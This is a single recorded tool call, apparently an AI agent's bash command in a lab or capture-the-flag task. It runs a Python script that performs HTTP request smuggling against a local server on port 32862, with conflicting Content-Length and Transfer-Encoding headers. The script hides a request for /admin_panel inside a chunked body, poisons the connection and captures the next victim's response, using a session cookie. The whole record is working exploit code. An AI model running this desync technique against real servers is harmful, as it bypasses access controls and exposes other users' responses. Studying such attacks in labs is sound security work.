# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, time, re\n\nCOOKIE='0lMa19JHSUEBUX410fkmv3fJcXmg6MMQGBgD-l4_H5c'\n\ndef smug(inner):\n    body=('0\\r\\n\\r\\n'+inner).encode()\n    data=(f'POST / HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session={COOKIE}\\r\\nContent-Length: {len(body)}\\r\\nTransfer-Encoding: chunked\\r\\n\\r\\n').encode()+body\n    s=socket.create_connection(('127.0.0.1',32862),timeout=5)\n    s.sendall(data)\n    return s\n\n# poison: smuggle GET /admin_panel with NO Connection: close so victim response goes back to victim\ninner='GET /admin_panel HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\n\\r\\n'\ns=smug(inner)\ntime.sleep(0.5)\nv=socket.create_connection(('127.0.0.1',32862),timeout=5)\nv.sendall(b'GET /dashboard HTTP/1.1\\r\\nHost: 127.0.0.1:32862\\r\\nCookie: session='+COOKIE.encode()+b'\\r\\n\\r\\n')\ndef rd(sock,tmo=4):\n    sock.settimeout(tmo); buf=b''\n    try:\n        while True:\n            c=sock.recv(4096)\n            if not c: break\n            buf+=c\n    except socket.timeout: pass\n    sock.close(); return buf\nb=rd(v)\nprint('victim len',len(b))\nopen('/tmp/hrs_poison1.bin','wb').write(b)\nprint(b[:400].decode(errors='replace'))\nEOF"},"identifier":"poison_adminpanel_no_close"}
```

